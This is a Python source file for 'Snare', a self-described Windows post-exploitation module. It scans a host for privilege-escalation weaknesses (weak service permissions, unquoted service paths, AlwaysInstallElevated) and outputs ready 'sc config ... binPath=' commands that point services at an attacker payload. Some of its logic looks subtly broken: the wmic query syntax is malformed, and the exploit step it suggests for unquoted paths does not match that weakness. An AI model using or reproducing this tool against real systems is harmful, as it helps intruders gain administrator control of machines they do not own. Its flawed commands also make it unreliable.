import json
import os
import platform
import subprocess
import re

class Snare:
    """
    A post-exploitation module for Windows local privilege escalation.
    """
    def __init__(self, dev_mode=False):
        self.results = {
            "weak_service_permissions": [],
            "unquoted_service_paths": [],
            "always_install_elevated": False,
        }
        # DEV_MODE allows testing on non-Windows systems with mock data
        self.dev_mode = dev_mode
        if platform.system() != "Windows" and self.dev_mode:
            print("[*] DEV_MODE enabled. Using mock data for checks.")

    def _run_command(self, command):
        """Helper to run a command and return its output."""
        try:
            # Using PowerShell to get more structured data where possible
            result = subprocess.run(command, capture_output=True, text=True, shell=True, check=True)
            return result.stdout
        except (subprocess.CalledProcessError, FileNotFoundError) as e:
            print(f"[!] Error running command '{command}': {e}")
            return ""

    def run_checks(self):
        """
        Runs all implemented privilege escalation checks.
        """
        if platform.system() != "Windows":
            if self.dev_mode:
                self._populate_mock_data()
            else:
                print("[!] Snare is designed to run on Windows. Skipping checks.")
            return

        self.check_weak_service_permissions()
        self.check_unquoted_service_paths()
        self.check_always_install_elevated()

    def _populate_mock_data(self):
        """Populates results with mock data for testing in non-Windows envs."""
        self.results["unquoted_service_paths"].append({
            "service_name": "Vulnerable Service",
            "path": "C:\\Program Files\\A Badly Coded App\\vuln.exe",
            "exploit_command": "sc config \"Vulnerable Service\" binPath= \"C:\\your\\payload.exe\""
        })
        self.results["always_install_elevated"] = True
        self.results["weak_service_permissions"].append({
            "service_name": "Another Vulnerable Service",
            "permissions": "BUILTIN\\Users have dangerous permissions: CC",
            "exploit_command": "sc config \"Another Vulnerable Service\" binPath= \"C:\\your\\payload.exe\""
        })

    def check_weak_service_permissions(self):
        """
        Checks for services where 'BUILTIN\\Users' has modification rights by parsing SDDL strings.
        This is a heuristic and may not be 100% accurate.
        """
        query_cmd = "sc query type= service state= all"
        output = self._run_command(query_cmd)
        if not output:
            return

        service_names = re.findall(r"SERVICE_NAME: (.*)", output)

        for service_name in service_names:
            service_name = service_name.strip()
            # We need to quote service names that contain spaces
            safe_service_name = f'"{service_name}"'
            sdshow_cmd = f"sc sdshow {safe_service_name}"
            sddl_output = self._run_command(sdshow_cmd)

            if not sddl_output:
                continue

            # Look for an ACE granting BUILTIN\\Users (BU) dangerous permissions
            # CC: SERVICE_CHANGE_CONFIG
            # WD: WRITE_DAC (change permissions)
            # WO: WRITE_OWNER (take ownership)
            # GA: GENERIC_ALL
            # We are looking for an Access-Allowed ACE for the Users group.
            # The pattern is (A;;...;;;BU)
            ace_matches = re.findall(r'\(A;;([A-Z]+);;;BU\)', sddl_output)
            for permissions in ace_matches:
                # Check for any of the dangerous permissions
                if any(p in permissions for p in ["CC", "WD", "WO", "GA"]):
                    self.results["weak_service_permissions"].append({
                        "service_name": service_name,
                        "permissions": f"BUILTIN\\Users have dangerous permissions: {permissions}",
                        "exploit_command": f"sc config \"{service_name}\" binPath= \"C:\\your\\payload.exe\""
                    })
                    break # Move to the next service

    def check_unquoted_service_paths(self):
        """
        Finds services with unquoted executable paths that contain spaces.
        """
        command = "wmic service get name,pathname where \"pathname like '% %' and pathname not like '\"%'\""
        output = self._run_command(command)

        if not output:
            return

        lines = output.strip().split('\n')
        if len(lines) <= 1:
            return

        for line in lines[1:]: # Skip header
            line = line.strip()
            if not line:
                continue

            # WMI output is fixed-width, but can be tricky. Let's find the first space after the name.
            parts = line.split(None, 1)
            if len(parts) == 2:
                service_name, path = parts
                self.results["unquoted_service_paths"].append({
                    "service_name": service_name,
                    "path": path,
                    "exploit_command": f"sc config \"{service_name}\" binPath= \"C:\\your\\payload.exe\"" # Example command
                })


    def check_always_install_elevated(self):
        """
        Checks if the AlwaysInstallElevated registry keys are set.
        """
        key_user = "HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer"
        key_machine = "HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer"

        try:
            # Check user policy
            user_cmd = f"reg query \"{key_user}\" /v AlwaysInstallElevated"
            user_output = self._run_command(user_cmd)
            user_key_set = "0x1" in user_output

            # Check machine policy
            machine_cmd = f"reg query \"{key_machine}\" /v AlwaysInstallElevated"
            machine_output = self._run_command(machine_cmd)
            machine_key_set = "0x1" in machine_output

            if user_key_set and machine_key_set:
                self.results["always_install_elevated"] = True
        except Exception as e:
            # This can fail if the keys don't exist, which is the secure default.
            pass

    def to_json(self):
        """
        Returns the results as a JSON string.
        """
        return json.dumps(self.results, indent=4)

if __name__ == '__main__':
    # In a real scenario, you wouldn't enable dev_mode on the target.
    # This is for demonstration and testing in a mixed-dev environment.
    is_dev = platform.system() != "Windows"
    snare = Snare(dev_mode=is_dev)
    snare.run_checks()
    print(snare.to_json())
